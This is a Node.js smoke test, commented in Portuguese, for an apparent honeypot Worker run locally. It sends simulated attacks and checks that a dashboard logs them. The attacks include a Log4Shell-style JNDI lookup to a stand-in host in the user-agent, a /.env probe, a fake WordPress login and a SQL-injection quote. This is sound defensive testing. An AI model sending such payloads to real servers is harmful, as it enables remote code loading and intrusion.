// Sobe o Worker localmente, envia ataques simulados e confere o painel.
// Uso: npm run smoke   (termina em menos de 1 minuto)
import { spawn, execFileSync } from "node:child_process";
import { createServer } from "node:net";
import assert from "node:assert/strict";

// Uma porta livre escolhida pelo sistema.
const port = await new Promise((resolve, reject) => {
  const srv = createServer().once("error", reject).listen(0, "127.0.0.1", () => {
    const { port: free } = srv.address();
    srv.close(() => resolve(free));
  });
});
const base = `http://127.0.0.1:${port}`;
const password = "senha-local-ficticia";
const auth = { authorization: "Basic " + Buffer.from(`admin:${password}`).toString("base64") };
const child = spawn(process.execPath, ["node_modules/wrangler/bin/wrangler.js", "dev", "--port", String(port), "--ip", "127.0.0.1", "--var", `DASHBOARD_PASSWORD:${password}`], { stdio: ["ignore", "pipe", "pipe"], env: { ...process.env, CI: "1", WRANGLER_SEND_METRICS: "false" } });
let log = "";
child.stdout.on("data", (d) => (log += d));
child.stderr.on("data", (d) => (log += d));
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const send = async (path, init = {}) => {
  const r = await fetch(base + path, { redirect: "manual", signal: AbortSignal.timeout(5000), ...init });
  return { status: r.status, text: await r.text() };
};

try {
  let up = false;
  for (let i = 0; i < 80 && !up; i++) {
    await sleep(500);
    up = await send("/_dashboard/").then((r) => r.status === 401, () => false);
  }
  assert.ok(up, "o Worker não arrancou");
  const before = JSON.parse((await send("/_dashboard/api/live", { headers: auth })).text).events[0]?.id || 0;

  assert.equal((await send("/.env")).status, 200);
  await send("/", { headers: { "user-agent": "${jndi:ldap://192.0.2.1/a}" } });
  await send("/wp-login.php", { method: "POST", headers: { "content-type": "application/x-www-form-urlencoded" }, body: "log=admin&pwd=Segredo-Ficticio-913" });

  let events = [];
  for (let i = 0; i < 20 && events.length < 3; i++) {
    await sleep(500);
    events = JSON.parse((await send(`/_dashboard/api/live?after=${before}`, { headers: auth })).text).events;
  }
  assert.equal(events.length, 3, "os 3 ataques deviam aparecer no painel");
  assert.ok(events.every((e) => e.ip), "o painel deve mostrar o IP");
  assert.ok(!JSON.stringify(events).includes("Segredo-Ficticio"), "a senha não pode ser guardada");
  for (const p of ["/", "/app.js", "/style.css", "/api/stats"]) assert.equal((await send(`/_dashboard${p}`, { headers: auth })).status, 200, p);
  for (const [p, st] of [["/", 200], ["/backup/", 200], ["/wp-config.php.bak", 200], ["/manager/html", 401], ["/produto.php?id=1%27", 500], ["/default.aspx", 200], ["/sistemas/", 200], ["/nao-existe-xyz", 404]]) assert.equal((await send(p)).status, st, p);
  console.log("OK:", events.map((e) => `${e.method} ${e.path} -> ${e.category}`).join(" | "));
} catch (err) {
  console.error(err, "\n--- log do wrangler ---\n" + log.slice(-3000));
  process.exitCode = 1;
} finally {
  if (process.platform === "win32") {
    try { execFileSync("taskkill", ["/PID", String(child.pid), "/T", "/F"], { stdio: "ignore" }); } catch { /* já terminou */ }
  } else child.kill();
}
